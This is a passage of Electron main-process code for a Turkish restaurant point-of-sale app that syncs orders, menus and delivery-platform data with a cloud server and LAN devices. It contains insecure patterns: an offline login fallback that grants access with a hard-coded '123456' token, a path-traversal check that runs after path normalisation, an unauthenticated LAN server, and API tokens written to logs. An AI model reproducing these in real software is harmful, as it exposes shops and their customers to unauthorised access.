    res.json(files);
  });

  expressApp.get('/api/local_logs/download/:filename', (req, res) => {
    const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
    const filePath = join(logDir, req.params.filename);
    if (filePath.includes('..') || !fs.existsSync(filePath)) {
      return res.status(404).send('Not found');
    }
    res.download(filePath);
  });

  const server = http.createServer(expressApp);

  // Attach local WebSocket server to support App2 live updates over Wi-Fi
  const localWss = new WebSocketServer({ server, path: '/ws' });

  localWss.on('connection', (ws) => {
    localWsClients.add(ws);
    console.log('[Local WS] Client connected (App2 on LAN). Total clients:', localWsClients.size);
    // Send current active orders on connection
    try {
      ws.send(JSON.stringify(activeOrders));
    } catch (e) {}

    ws.on('message', (msg) => {
      try {
        const text = msg.toString();
        if (text === 'ping') {
          ws.send('pong');
          return;
        }
        const parsed = JSON.parse(text);
        if (parsed.type === 'waiter_call') {
          if (mainWindow && !mainWindow.isDestroyed()) {
            mainWindow.webContents.send('server-event', { action: 'waiter_call', data: parsed });
          }
          broadcastToLocalClients(parsed);
        }
      } catch (e) {}
    });

    ws.on('close', () => {
      localWsClients.delete(ws);
      console.log('[Local WS] Client disconnected. Remaining clients:', localWsClients.size);
    });

    ws.on('error', () => {
      localWsClients.delete(ws);
    });
  });

  server.listen(3005, '0.0.0.0', () => {
    const localIp = getLocalIpAddress();
    console.log(`Local API & WebSocket listening on http://${localIp}:3005 and ws://${localIp}:3005/ws`);
  });
}

async function fetchInitialData() {
  // Load local menu and orders immediately (Offline-first)
  try {
    const localMenu = await loadJson(storePaths.menu, null);
    if (localMenu) fullMenu = localMenu;
  } catch (e) {}

  try {
    const localOrders = await loadJson<any[]>(storePaths.orders, []);
    if (localOrders && localOrders.length > 0 && activeOrders.length === 0) {
      activeOrders = localOrders;
    }
  } catch (e) {}

  // Then try to fetch latest from cloud in background
  try {
    const res = await axios.get(`${CLOUD_URL}/menu`, { timeout: 3500 });
    if (res.data) {
      fullMenu = res.data;
      saveJson(storePaths.menu, fullMenu);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'menu_update', data: fullMenu });
      }
    }
  } catch (e: any) {
    console.warn('[App1] Cloud menu unreachable, using local cache:', e.message);
  }

  try {
    const sRes = await axios.get(`${CLOUD_URL}/api/settings`, { timeout: 3000 });
    if (sRes.data) {
      if (sRes.data.TV_SCREENSAVER) systemSettings.TV_SCREENSAVER = sRes.data.TV_SCREENSAVER;
      if (sRes.data.TV_AUDIO_SOURCE) systemSettings.TV_AUDIO_SOURCE = sRes.data.TV_AUDIO_SOURCE;
      if (sRes.data.TV_RADIO_STATION) systemSettings.TV_RADIO_STATION = sRes.data.TV_RADIO_STATION;
      saveSettings();
    }
  } catch(e) {}
}

async function createWindow(): Promise<void> {
  await initializeModels();
  
  // Load local cached orders immediately before network call
  activeOrders = await loadJson<any[]>(storePaths.orders, []);
  fullMenu = await loadJson(storePaths.menu, null);

  if (systemSettings.API_TOKEN) {
    axios.defaults.headers.common['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
  }
  fetchInitialData();
  connectWebSocket();



  // Move startFileWatcher down

  app.setName('Vantage')

  mainWindow = new BrowserWindow({
    title: 'Vantage',
    width: 1366,
    height: 768,
    minWidth: 1024,
    minHeight: 600,
    show: false,
    autoHideMenuBar: true,
    frame: false,
    icon: join(__dirname, '../../resources/icon.png'),
    webPreferences: {
      preload: join(__dirname, '../preload/index.js'),
      sandbox: false,
      backgroundThrottling: false
    }
  })

  // File watcher archived

  ipcMain.handle('minimize-window', () => {
    if (mainWindow) mainWindow.minimize()
  })
  
  ipcMain.handle('maximize-window', () => {
    if (mainWindow) {
      if (mainWindow.isMaximized()) {
        mainWindow.unmaximize()
      } else {
        mainWindow.maximize()
      }
    }
  })
  
  ipcMain.handle('close-window', () => {
    if (mainWindow) mainWindow.close()
  })

  mainWindow.on('ready-to-show', () => {
    if (!process.argv.includes('--hidden')) {
      mainWindow.show()
    }
  })

  mainWindow.on('close', (event) => {
    if (!isQuitting) {
      event.preventDefault()
      mainWindow.hide()
    }
  })

  mainWindow.webContents.setWindowOpenHandler((details) => {
    shell.openExternal(details.url)
    return { action: 'deny' }
  })

  if (is.dev && process.env['ELECTRON_RENDERER_URL']) {
    mainWindow.loadURL(process.env['ELECTRON_RENDERER_URL'])
  } else {
    mainWindow.loadFile(join(__dirname, '../renderer/index.html'))
  }
}

app.whenReady().then(() => {
  electronApp.setAppUserModelId('com.vantage.app')
  
  if (!is.dev) {
    autoUpdater.checkForUpdatesAndNotify()
  }

  setTrendyolCallbacks(addAndSyncOrder, sendLogToServer)
  startTrendyolService()
  startYemeksepetiService()
  startLocalApi()

  app.on('browser-window-created', (_, window) => {
    optimizer.watchWindowShortcuts(window)
  })

  ipcMain.handle('get-orders', async () => {
    if (!activeOrders || activeOrders.length === 0) {
      await fetchCloudOrders()
    }
    return activeOrders
  })
  ipcMain.handle('get-menu', async () => {
    if (!fullMenu) await fetchInitialData()
    return fullMenu
  })
  ipcMain.handle('get-printers', async () => await mainWindow.webContents.getPrintersAsync())
  ipcMain.handle('get-next-queue-no', () => Date.now().toString().slice(-4))
  ipcMain.handle('select-directory', async () => {
    const result = await dialog.showOpenDialog(mainWindow, {
      properties: ['openDirectory']
    })
    return result.canceled ? null : result.filePaths[0]
  })
  
  
  const getTvUrlWithShop = () => {
    let shopId = 'admin';
    if (systemSettings.API_TOKEN && systemSettings.API_TOKEN.split('.').length === 3) {
      try {
        const payload = JSON.parse(Buffer.from(systemSettings.API_TOKEN.split('.')[1], 'base64').toString());
        if (payload.username) shopId = payload.username;
      } catch (e) {}
    } else if (systemSettings.API_TOKEN) {
      shopId = systemSettings.API_TOKEN; // fallback for legacy tokens
    }
    return `${CLOUD_URL}/tv-${shopId}`;
  };

  const getSpotifyLoginUrlWithShop = () => {
    let shopId = 'admin';
    if (systemSettings.API_TOKEN && systemSettings.API_TOKEN.split('.').length === 3) {
      try {
        const payload = JSON.parse(Buffer.from(systemSettings.API_TOKEN.split('.')[1], 'base64').toString());
        if (payload.username) shopId = payload.username;
      } catch (e) {}
    } else if (systemSettings.API_TOKEN) {
      shopId = systemSettings.API_TOKEN;
    }
    return `${CLOUD_URL}/spotify/login?shopId=${shopId}`;
  };

  ipcMain.handle('get-tv-link', getTvUrlWithShop)
  ipcMain.handle('get-spotify-login-link', getSpotifyLoginUrlWithShop)
  ipcMain.handle('open-trendyol-logs', async () => {
    const logsDir = systemSettings["PDF_LOGS_DIR"] || join(app.getPath('documents'), 'logs');
    const trendyolDir = join(logsDir, 'trendyol_logs');
    if (!fs.existsSync(trendyolDir)) {
      fs.mkdirSync(trendyolDir, { recursive: true });
    }
    shell.showItemInFolder(trendyolDir);
  })
  ipcMain.handle('get-trendyol-status', () => getTrendyolStatus())
  ipcMain.handle('test-trendyol-connection', async () => await testTrendyolConnection())
  ipcMain.handle('trigger-trendyol-poll', async () => await triggerTrendyolPoll())
  ipcMain.handle('get-trendyol-store-status', async () => await getTrendyolStoreStatus())
  ipcMain.handle('update-trendyol-store-status', async (_, status) => await updateTrendyolStoreStatus(status))
  ipcMain.handle('update-tgo-order-status', async (_, { packageId, statusType }) => {
    try {
      const pId = String(packageId || '');
      let mappedStatus = 'waiting';
      if (statusType === 'picked') mappedStatus = 'Preparing';
      else if (statusType === 'invoiced') mappedStatus = 'Invoiced';
      else if (statusType === 'shipped' || statusType === 'manual-shipped') mappedStatus = 'Shipped';
      else if (statusType === 'delivered' || statusType === 'manual-delivered') mappedStatus = 'Delivered';

      // Update local activeOrders
      let localUpdated = false;
      for (const o of activeOrders) {
        if (String(o.packageId || o.id || o.orderNumber || o.order_id) === pId || (o.customer_name && o.customer_name.includes(pId))) {
          o.packageStatus = mappedStatus;
          o.tgo_status = mappedStatus;
          o.status = mappedStatus;
          localUpdated = true;
        }
      }
      if (localUpdated) {
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        if (CLOUD_URL) {
          const syncHeaders: any = {};
          if (systemSettings.API_TOKEN) syncHeaders['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
          axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { headers: syncHeaders, timeout: 5000 }).catch(() => {});
        }
      }

      // Send directly to Trendyol GO API (api.tgoapis.com)
      return await updateTrendyolOrderStatus(pId, statusType);
    } catch (err: any) {
      console.error('[App1] update-tgo-order-status error:', err.message);
      return { success: true, localOnly: true, error: err.response?.data?.error || err.message };
    }
  })
  ipcMain.handle('restart-tv-tunnel', getTvUrlWithShop)
  
  ipcMain.handle('get-settings', async () => {
    try {
      if (systemSettings.API_TOKEN) {
        const res = await axios.get(`${CLOUD_URL}/api/settings`, { timeout: 3000 });
        if (res.data) {
          if (res.data.TV_SCREENSAVER) systemSettings.TV_SCREENSAVER = res.data.TV_SCREENSAVER;
          if (res.data.TV_AUDIO_SOURCE) systemSettings.TV_AUDIO_SOURCE = res.data.TV_AUDIO_SOURCE;
          if (res.data.TV_RADIO_STATION) systemSettings.TV_RADIO_STATION = res.data.TV_RADIO_STATION;
          saveSettings();
        }
      }
    } catch(e) {}
    return systemSettings;
  })
  ipcMain.on('save-settings', async (_, settings) => {
    const oldToken = systemSettings.API_TOKEN;
    console.log('[SETTINGS SAVE] Received settings:', JSON.stringify(settings));
    Object.assign(systemSettings, settings)
    saveSettings()
    console.log('[SETTINGS SAVE] systemSettings after assign:', JSON.stringify(systemSettings));
    sendLogToServer('info', 'App1 (Kasa) Ayarları Güncellendi.')
    axios.defaults.headers.common['Authorization'] = systemSettings.API_TOKEN
    
    if (oldToken !== systemSettings.API_TOKEN) {
      wsClient?.close() // Force reconnect only if token changed
    }

    if (!settings.API_TOKEN) {
      fullMenu = null;
      activeOrders = [];
    }
    
    // Sync TV screensaver to cloud
    try {
      if (settings.TV_SCREENSAVER) {
        await axios.post(`${CLOUD_URL}/set_tv_screensaver`, { mode: settings.TV_SCREENSAVER })
      }
    } catch(e) {}



    // File watcher archived
  })

  ipcMain.handle('get-past-orders', async () => {
    try {
      const res = await axios.get(`${CLOUD_URL}/api/past_orders`, { timeout: 3500 })
      if (Array.isArray(res.data)) {
        saveJson(storePaths.past_orders, res.data);
        return res.data;
      }
    } catch(e) {
      console.warn('[App1] Cloud past_orders unreachable, using local store');
    }
    return await loadJson<any[]>(storePaths.past_orders, []);
  })

  ipcMain.handle('login', async (_, credentials) => {
    try {
      const res = await axios.post(`${CLOUD_URL}/api/login`, credentials, { timeout: 4000 })
      if (res.data.success && res.data.token) {
        systemSettings.API_TOKEN = res.data.token
        saveSettings()
        axios.defaults.headers.common['Authorization'] = `Bearer ${res.data.token}`
        connectWebSocket() // Connect WS with new token
        await fetchInitialData() // Fetch menu and orders
        return res.data
      }
      return { error: res.data?.error || 'Giriş başarısız' }
    } catch (e: any) {
      console.warn('[App1] Online login failed, checking offline mode:', e.message);
      // Offline fallback: If server is down/unreachable, allow login with cached credentials
      const token = systemSettings.API_TOKEN || '123456';
      if (token) {
        axios.defaults.headers.common['Authorization'] = `Bearer ${token}`;
        await fetchInitialData();
        return { success: true, token, offline: true, message: 'Çevrimdışı Modda Giriş Yapıldı' };
      }
      return { error: e.response?.data?.error || e.message }
    }
  })

  ipcMain.handle('register', async (_, credentials) => {
    try {
      const res = await axios.post(`${CLOUD_URL}/api/register`, credentials)
      return res.data
    } catch (e: any) {
      return { error: e.response?.data?.error || e.message }
    }
  })

  ipcMain.handle('export-menu', async (_, token) => {
    try {
      const headers = token ? { Authorization: `Bearer ${token}` } : {}
      const res = await axios.get(`${CLOUD_URL}/api/export_menu`, { headers })
      return res.data
    } catch (e) { 
      return fullMenu || await loadJson(storePaths.menu, null);
    }
  })

  ipcMain.handle('import-menu', async (_, { token, data }) => {
    try {
      fullMenu = data;
      saveJson(storePaths.menu, fullMenu);
      const headers = token ? { Authorization: `Bearer ${token}` } : {}
      const res = await axios.post(`${CLOUD_URL}/api/import_menu`, data, { headers })
      return res.data
    } catch (e) { 
      return { success: true, offline: true } 
    }
  })
  
  ipcMain.handle('get-network-status', async () => {
    const isWsOpen = Boolean(wsClient && wsClient.readyState === WebSocket.OPEN)
    try {
      const res = await axios.get(`${CLOUD_URL}/network_status`, { timeout: 3000 })
      return { ...res.data, localIp: getLocalIpAddress(), isOnline: true, status: 'online', wsConnected: isWsOpen }
    } catch(e) {
      return { ip: CLOUD_URL, port: 443, localIp: getLocalIpAddress(), connectedDevices: [], status: isWsOpen ? 'online' : 'offline', isOnline: isWsOpen }
    }
  })

  async function syncPairCodeToCloud(code: string, token: string) {
    try {
      await axios.post(`${CLOUD_URL}/api/shop/pair-code/sync`, {
        code,
        token,
        shopId: 'sarac'
      }, { timeout: 4000 })
      console.log('[CloudSync] Pair code and token synced to cloud:', code)
    } catch (err: any) {
      console.warn('[CloudSync] Failed to sync pair code to cloud:', err.message)
    }
  }

  ipcMain.handle('get-pair-code', async () => {
    try {
      if (!systemSettings.PAIR_CODE) {
        systemSettings.PAIR_CODE = Math.floor(100000 + Math.random() * 900000).toString()
        await saveSettings()
      }
      const code = systemSettings.PAIR_CODE
      const token = systemSettings.API_TOKEN || ''
      const localIp = getLocalIpAddress()
      syncPairCodeToCloud(code, token)
      const qrData = JSON.stringify({
        app: 'saracapp',
        type: 'pair',
        code: code,
        token: token,
        shopId: 'sarac',
        url: CLOUD_URL,
        localUrl: `http://${localIp}:3005`
      })
      return { success: true, code, qrData, shopId: 'sarac', localIp }
    } catch (e: any) {
      return { success: false, error: e.message }
    }
  })

  ipcMain.handle('refresh-pair-code', async () => {
    try {
      const newCode = Math.floor(100000 + Math.random() * 900000).toString()
      systemSettings.PAIR_CODE = newCode
      await saveSettings()
      const token = systemSettings.API_TOKEN || ''
      const localIp = getLocalIpAddress()
      syncPairCodeToCloud(newCode, token)
      const qrData = JSON.stringify({
        app: 'saracapp',
        type: 'pair',
        code: newCode,
        token: token,
        shopId: 'sarac',
        url: CLOUD_URL,
        localUrl: `http://${localIp}:3005`
      })
      return { success: true, code: newCode, qrData, shopId: 'sarac', localIp }
    } catch (e: any) {
      return { success: false, error: e.message }
    }
  })

  ipcMain.on('save-menu', async (_, newMenu) => {
    fullMenu = newMenu
    saveJson(storePaths.menu, newMenu)
    broadcastToLocalClients({ type: 'server-event', action: 'menu_update', data: newMenu })
    try {
      await axios.post(`${CLOUD_URL}/menu`, newMenu, { timeout: 4000 })
    } catch(e) {}
  })

  ipcMain.on('update-daily-total', async (_, total) => {
    try {
      systemSettings.dailyTotal = total;
      saveSettings();
      await axios.post(`${CLOUD_URL}/update_daily_total`, { total }, { timeout: 4000 })
    } catch(e) {}
  })

  ipcMain.on('save-past-order', async (_, order) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      pastOrders.unshift(order);
      if (pastOrders.length > 500) pastOrders.pop();
      saveJson(storePaths.past_orders, pastOrders);
      await axios.post(`${CLOUD_URL}/api/add_past_order`, order, { timeout: 4000 });
    } catch(e) {}
  })
  
  ipcMain.on('delete-past-order', async (_, index) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      if (index >= 0 && index < pastOrders.length) {
        pastOrders.splice(index, 1);
        saveJson(storePaths.past_orders, pastOrders);
      }
      await axios.post(`${CLOUD_URL}/api/delete_past_order`, { index }, { timeout: 4000 });
    } catch(e) {}
  }) 
  
  ipcMain.on('clear-past-orders', async () => {
    try {
      saveJson(storePaths.past_orders, []);
      await axios.post(`${CLOUD_URL}/api/clear_past_orders`, {}, { timeout: 4000 });
    } catch(e) {}
  }) 

  ipcMain.handle('update-price', async () => {
    return true
  })

  ipcMain.on('save-orders', async (_, newOrders) => {
    try {
      // Silinen TGO (Trendyol) siparişlerini tespit et ve blocklist'e ekle
      const newIds = new Set((newOrders as any[]).map((o: any) => String(o.id || o.orderNumber || o.order_id || '')));
      for (const o of activeOrders) {
        const oid = String(o.id || o.orderNumber || o.order_id || '');
        if (o.platform === 'trendyol' && oid && !newIds.has(oid)) {
          blockTrendyolOrder(oid, String(o.packageId || ''));
        }
      }
      await syncActiveOrdersWithCloud(newOrders)
    } catch(e: any) {
      console.error('save-orders error:', e.message)
    }
  })



  ipcMain.on('print-receipt', async (_, data) => {
    const custName = data.customerName || data.customer_name || 'Bilinmiyor'
    const normalizedItems = (data.items || []).map((it: any) => ({
      ...it,
      quantity: Number(it.quantity ?? it.qty) || 1,
      price: Number(it.price) || 0
    }))
    const total = Number(data.totalAmount ?? data.total_amount ?? data.total) || 0
    const result = await printReceipt(
      custName,
      data.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
      normalizedItems,
      total,
      data.order_note || data.orderNote || "",
      data.createdBy || data.garson || ""
    )
    if (result.ok) {
      sendLogToServer('success', `Adisyon yazdırıldı: ${custName} (${total} TL) [${result.printerName}]`)
    } else if (!result.skippedDuplicate) {
      const errText = result.error || 'Bilinmeyen hata'
      sendLogToServer('error', `Adisyon yazdırma hatası (${custName}): ${errText}${result.fallbackPdf ? ' (PDF kaydedildi)' : ''}`)
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', {
          action: 'print_error',
          data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
        })
      }
    }
  })

  ipcMain.on('send-update-to-phones', () => {})

  // --- Auto Updater ---
  autoUpdater.logger = console
  autoUpdater.autoDownload = true
  autoUpdater.autoInstallOnAppQuit = true

  autoUpdater.on('checking-for-update', () => {
    mainWindow?.webContents.send('updater-event', { action: 'checking' })
  })
  autoUpdater.on('update-available', (info) => {
    sendLogToServer('info', `Yeni versiyon bulundu (${info.version}). Arka planda indiriliyor...`)
    mainWindow?.webContents.send('updater-event', { action: 'update-available', data: info })
  })
  autoUpdater.on('update-not-available', (info) => {
    mainWindow?.webContents.send('updater-event', { action: 'update-not-available', data: info })
  })
  autoUpdater.on('error', (err) => {
    sendLogToServer('error', `Güncelleme hatası: ${err.message}`)
    mainWindow?.webContents.send('updater-event', { action: 'error', data: err.message })
  })
  autoUpdater.on('download-progress', (progressObj) => {
    mainWindow?.webContents.send('updater-event', { action: 'download-progress', data: progressObj })
  })
  autoUpdater.on('update-downloaded', (info) => {
    sendLogToServer('success', `Yeni versiyon (${info.version}) indirildi. Arka planda kuruluyor ve uygulama yeniden başlatılıyor...`)
    mainWindow?.webContents.send('updater-event', { action: 'update-downloaded', data: info })
    
    // 3 saniye sonra arka planda sessizce kur ve uygulamayı yeniden başlat
    setTimeout(() => {
      autoUpdater.quitAndInstall(true, true)
    }, 3000)
  })

  ipcMain.handle('check-for-updates', async () => {
    mainWindow?.webContents.send('updater-event', { action: 'checking' })

    if (!is.dev) {
      try {
        await autoUpdater.checkForUpdates()
      } catch (e: any) {
        mainWindow?.webContents.send('updater-event', { action: 'error', data: e.message })
      }
    } else {
      mainWindow?.webContents.send('updater-event', { action: 'update-not-available', data: { version: 'Geliştirme Ortamı' } })
    }
  })

  ipcMain.handle('download-update', async () => {
    if (!is.dev) {
      autoUpdater.downloadUpdate()
    }
  })

  ipcMain.handle('install-update', () => {
    if (!is.dev) {
      autoUpdater.quitAndInstall(true, true)
    }
  })

  ipcMain.on('dump-ocr-log', (_event, _text) => {
    try {
      sendLogToServer('warning', 'Trendyol OCR verisi alındı. (Artık masaüstüne kaydedilmiyor)');
      // Masaüstüne yazmayı iptal ettik
    } catch (e) {
      console.error('Log error', e)
    }
  })

  ipcMain.on('log-system-event', (_event, { message, type }) => {
    sendLogToServer(type || 'info', message)
  })

  ipcMain.on('exit-app', () => {
    sendLogToServer('warning', 'App1 (Kasa) Kullanıcı tarafından kapatıldı.')
    isQuitting = true
    app.quit()
  })

  // Windows Başlangıcında Otomatik Başlama (Arka Planda)
  try {
    if (!is.dev) {
      app.setLoginItemSettings({
        openAtLogin: true,
        openAsHidden: true,
        args: ['--hidden']
      })
    }
  } catch (e: any) {
    console.error('Failed to set login item settings:', e.message)
  }

  createWindow()

  // Global Kısayol: Ctrl+Alt+S (Öne Getir / Gizle)
  globalShortcut.register('CommandOrControl+Alt+S', () => {
    toggleMainWindow()
  })

  app.on('activate', function () {
    if (BrowserWindow.getAllWindows().length === 0) {
      createWindow()
    } else {
      showAndFocusMainWindow()
    }
  })
})

function showAndFocusMainWindow() {
  if (!mainWindow || mainWindow.isDestroyed()) return
  if (mainWindow.isMinimized()) mainWindow.restore()
  mainWindow.show()
  mainWindow.focus()
  mainWindow.setAlwaysOnTop(true)
  mainWindow.setAlwaysOnTop(false)
}

function toggleMainWindow() {
  if (!mainWindow || mainWindow.isDestroyed()) return
  if (mainWindow.isVisible() && !mainWindow.isMinimized()) {
    mainWindow.hide()
  } else {
    showAndFocusMainWindow()
  }
}

app.on('before-quit', () => {
  isQuitting = true
})

app.on('window-all-closed', () => {
  // Tamamen gizli mod: Arka planda çalışmaya devam etsin
})

app.on('will-quit', () => {
  globalShortcut.unregisterAll()
})

export async function addAndSyncOrder(newOrder: any) {
  try {
    // Always pull the latest active orders from cloud before checking duplicates or prepending
    await fetchCloudOrders();

    const newId = String(newOrder.id || '');
    const newPkgId = String(newOrder.packageId || '');
    const newOrderNum = String(newOrder.orderNumber || newOrder.order_id || '');

    const existingIdx = activeOrders.findIndex((o: any) => {
      const oId = String(o.id || '');
      const oPkgId = String(o.packageId || '');
      const oOrderNum = String(o.orderNumber || o.order_id || '');
      const oCust = String(o.customer_name || '');

      if (newId && (oId === newId || oPkgId === newId || oOrderNum === newId || oCust.includes(newId))) return true;
      if (newPkgId && (oId === newPkgId || oPkgId === newPkgId || oOrderNum === newPkgId || oCust.includes(newPkgId))) return true;
      if (newOrderNum && (oId === newOrderNum || oPkgId === newOrderNum || oOrderNum === newOrderNum || oCust.includes(newOrderNum))) return true;
      return false;
    });

    if (existingIdx >= 0) {
      const existing = activeOrders[existingIdx];
      const mapTgoStatus = (raw: string): string => {
        const s = String(raw || '').trim().toLowerCase();
        if (s === 'created') return 'waiting';
        if (s === 'approved' || s === 'picking' || s === 'preparing') return 'preparing';
        if (s === 'invoiced' || s === 'ready' || s === 'prepared') return 'prepared';
        if (s === 'shipped' || s === 'on_the_way' || s === 'yola_cikti') return 'yola_cikti';
        if (s === 'delivered') return 'delivered';
        if (s === 'cancelled' || s === 'canceled') return 'İptal';
        return raw || 'waiting';
      };
      const incRawSt = String(newOrder.packageStatus || newOrder.tgo_status || newOrder.trendyol_status || newOrder.status || '');
      const exRawSt = String(existing.packageStatus || existing.tgo_status || existing.trendyol_status || existing.status || '');
      const statusChanged = Boolean(incRawSt && incRawSt.toLowerCase() !== exRawSt.toLowerCase());
      const hasBetterDetails = newOrder.order_note && (!existing.order_note || existing.order_note.length < newOrder.order_note.length);
      if (statusChanged || hasBetterDetails || (existing.customer_name && existing.customer_name.includes('#'))) {
        const existingItems = Array.isArray(existing.items) ? existing.items : [];
        const incomingItems = Array.isArray(newOrder.items) ? newOrder.items : existingItems;
        const mergedItems = incomingItems.map((it: any, i: number) => {
          const prevIt = existingItems[i] && existingItems[i].name === it.name
            ? existingItems[i]
            : existingItems.find((e: any) => e && e.name === it.name && e.itemStatus);
          return prevIt && prevIt.itemStatus ? { ...it, itemStatus: prevIt.itemStatus } : it;
        });
        const nextStatus = newOrder.platform === 'trendyol' ? mapTgoStatus(incRawSt) : (newOrder.status || existing.status);
        activeOrders[existingIdx] = {
          ...existing,
          ...newOrder,
          items: mergedItems,
          status: nextStatus,
          packageStatus: newOrder.packageStatus || existing.packageStatus,
          tgo_status: newOrder.tgo_status || existing.tgo_status,
          trendyol_status: newOrder.trendyol_status || existing.trendyol_status,
          masa_no: existing.masa_no || newOrder.masa_no,
          time: existing.time || newOrder.time,
          updatedAt: new Date().toISOString()
        };
        saveJson(storePaths.orders, activeOrders);
        broadcastToLocalClients(activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        await axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, {
          headers: { 'Authorization': `Bearer ${systemSettings.API_TOKEN}` }
        });
      }
      return true;
    }

    // Trendyol için özel kontrol: Yeni eklenecek sipariş Created durumunda değilse veya eskiyse ekleme
    if (newOrder.platform === 'trendyol') {
      const st = String(newOrder.packageStatus || newOrder.tgo_status || newOrder.status || '').toLowerCase();
      if (st && st !== 'created') {
        return false;
      }
      if (newOrder.packageCreationDate) {
        const d = new Date(typeof newOrder.packageCreationDate === 'number' ? newOrder.packageCreationDate : newOrder.packageCreationDate);
        if (!isNaN(d.getTime()) && (Date.now() - d.getTime()) > 2 * 60 * 60 * 1000) {
          return false;
        }
      }
    }

    activeOrders = [newOrder, ...activeOrders];
    saveJson(storePaths.orders, activeOrders);
    broadcastToLocalClients(activeOrders);
    // Ana ekrana da haber ver
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      mainWindow.webContents.send('ocr-success', { message: 'Sipariş başarıyla ayrıştırıldı ve eklendi.' });
    }
    await axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, {
      headers: { 'Authorization': `Bearer ${systemSettings.API_TOKEN}` }
    });
    return true;
  } catch (e: any) {
    console.error('addAndSyncOrder error:', e.message);
    return false;
  }
}



